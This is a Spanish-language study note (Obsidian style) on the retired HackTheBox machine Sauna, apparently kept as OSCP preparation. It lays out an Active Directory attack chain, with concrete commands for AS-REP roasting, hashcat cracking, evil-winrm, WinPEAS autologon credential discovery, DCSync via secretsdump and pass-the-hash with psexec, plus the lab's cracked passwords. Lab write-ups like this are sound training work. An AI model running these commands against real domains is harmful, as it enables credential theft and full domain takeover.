---
tipo: fuente
autor: "HackTheBox"
url: "https://app.hackthebox.com/machines/Sauna"
formato: máquina
leido: 
aliases:
  - HTB Sauna
  - Sauna
tags:
  - dominio/ad
  - plataforma/windows
---

# @htb-sauna

## De qué va

Máquina **Sauna** de HackTheBox (Windows, AD, Fácil, retirada). Cadena **web → DA** de manual: los nombres del "equipo" en la web generan usuarios, un **AS-REP Roast** da el foothold, una cred de **autologon** mueve lateral, y **BloodHound** revela **DCSync**.

## Cadena en una línea

`about.html` lista empleados → `username-anarchy` genera users → **AS-REP Roasting** (`GetNPUsers`) saca el hash de `fsmith` (sin pre-auth) → `hashcat -m 18200` → `Thestrokes23` → `evil-winrm` → **WinPEAS** halla cred de **autologon** `svc_loanmgr` → **BloodHound** muestra `DS-Replication-Get-Changes-All` → **DCSync** (`secretsdump`) del hash de `Administrator` → **Pass-the-Hash** → `SYSTEM`.

## Foothold — AS-REP Roasting

> **Técnica:** [[MOC - AD enumeración]] · [[AS-REP Roasting]] · [[Generación de listas de usuarios - matriz de referencia]] · [[Cracking de hashes - matriz de referencia]]
>
> 1. LDAP anónimo y SMB null no dan nada. En `about.html` hay nombres completos del equipo → `username-anarchy` genera `fsmith`, `f.smith`, etc.
> 2. **AS-REP Roast:** `impacket-GetNPUsers egotistical-bank.local/ -request -no-pass -usersfile unames.txt` → `fsmith` tiene **pre-auth deshabilitada** → hash `$krb5asrep$`. `hashcat -m 18200 rockyou` → `Thestrokes23`.
> 3. **Confirma:** `evil-winrm -u fsmith -p Thestrokes23`; `user.txt`.

^foothold

## Lateral — autologon

> **Técnica:** [[Credenciales de autologon en registro]] · [[WinPEAS - enumeración]]
>
> 1. **WinPEAS** lee `HKLM\...\Winlogon`: `svc_loanmgr` con pass en claro `Moneymakestheworldgoround!`.
> 2. **Confirma:** `evil-winrm -u svc_loanmgr -p ...` (está en Remote Management Users).

^lateral

## Root — DCSync + Pass-the-Hash

> **Técnica:** [[MOC - AD volcado de credenciales]] · [[DCSync]] · [[AD volcado de credenciales - matriz de referencia]] · [[Pass-the-Hash]]
>
> 1. `bloodhound-python -c All` → `svc_loanmgr` tiene **DS-Replication-Get-Changes-All** (DCSync).
> 2. `secretsdump egotistical-bank/svc_loanmgr@... -just-dc-user Administrator` → hash NTLM del admin.
> 3. **Confirma:** `psexec administrator@... -hashes :<ntlm>` (PtH) → `NT AUTHORITY\SYSTEM`; `root.txt`.

^root

## Qué me llevo

- [ ] Técnicas que alimenta este box → [[AS-REP Roasting]] · [[DCSync]] · [[Pass-the-Hash]] · [[Credenciales de autologon en registro]] (`probado:` → fecha real **solo si lo corrí**, `contexto: htb-sauna`)
- [ ] Candidato a fila de matriz: **nombres públicos → `username-anarchy` → AS-REP Roast** (cadena de enumeración sin creds).
- [ ] Candidato a zettel: **autologon en registro** (`DefaultPassword` en Winlogon) como fuente de creds. Enlace naranja arriba.

## Notas

El box AD "de libro" para OSCP: cada paso es una técnica canónica distinta (AS-REP, autologon, BloodHound, DCSync, PtH). La lección vertebral: **enumeración sin credenciales** (nombres en la web) alcanza para AS-REP Roast si hay una cuenta sin pre-auth. El cierre DCSync→PtH es el patrón de dominación de dominio más repetido.
